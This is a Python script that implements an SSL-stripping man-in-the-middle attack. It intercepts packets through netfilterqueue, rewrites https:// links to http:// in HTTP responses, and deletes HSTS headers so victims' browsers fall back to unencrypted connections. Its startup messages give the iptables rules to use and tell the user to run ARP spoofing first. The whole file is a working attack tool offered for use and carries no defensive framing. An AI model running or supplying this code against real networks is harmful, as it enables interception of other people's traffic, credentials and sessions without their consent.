#!/usr/bin/env python3

import argparse
import scapy.all as scapy
import netfilterqueue
from scapy.layers import http


def get_arguments():
    parser = argparse.ArgumentParser(description="Strip HTTPS from HTTP responses to downgrade connections")
    parser.add_argument("-q", "--queue", dest="queue_num", type=int, default=0, help="NFQUEUE number (default: 0)")
    return parser.parse_args()


def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())

    if scapy_packet.haslayer(scapy.Raw):
        load = scapy_packet[scapy.Raw].load

        # Strip HTTPS redirects from HTTP responses (port 80 responses)
        if scapy_packet.haslayer(scapy.TCP) and scapy_packet[scapy.TCP].sport == 80:
            if b"https" in load or b"HTTPS" in load:
                print("[+] HTTPS found — stripping to HTTP")
                load = load.replace(b"https://", b"http://")
                load = load.replace(b"HTTPS://", b"HTTP://")
                scapy_packet[scapy.Raw].load = load

                # Strip HSTS header so browser doesn't force HTTPS
                load = scapy_packet[scapy.Raw].load
                load = strip_hsts(load)
                scapy_packet[scapy.Raw].load = load

                del scapy_packet[scapy.IP].len
                del scapy_packet[scapy.IP].chksum
                del scapy_packet[scapy.TCP].chksum
                packet.set_payload(bytes(scapy_packet))

    packet.accept()


def strip_hsts(load):
    """Remove Strict-Transport-Security header from HTTP response."""
    lines = load.split(b"\r\n")
    filtered = [line for line in lines if not line.lower().startswith(b"strict-transport-security")]
    return b"\r\n".join(filtered)


if __name__ == "__main__":
    options = get_arguments()

    print("[*] SSL Strip running...")
    print("[*] Make sure you have set up iptables and ARP spoofing first.")
    print("[*] Required iptables rules:")
    print("    iptables -I FORWARD -j NFQUEUE --queue-num 0   (for remote target)")
    print("    iptables -I OUTPUT  -j NFQUEUE --queue-num 0   (for local machine)")
    print("    iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080")
    print("[*] Press CTRL+C to stop.\n")

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(options.queue_num, process_packet)
    try:
        queue.run()
    except KeyboardInterrupt:
        print("\n[-] Stopping SSL Strip...")
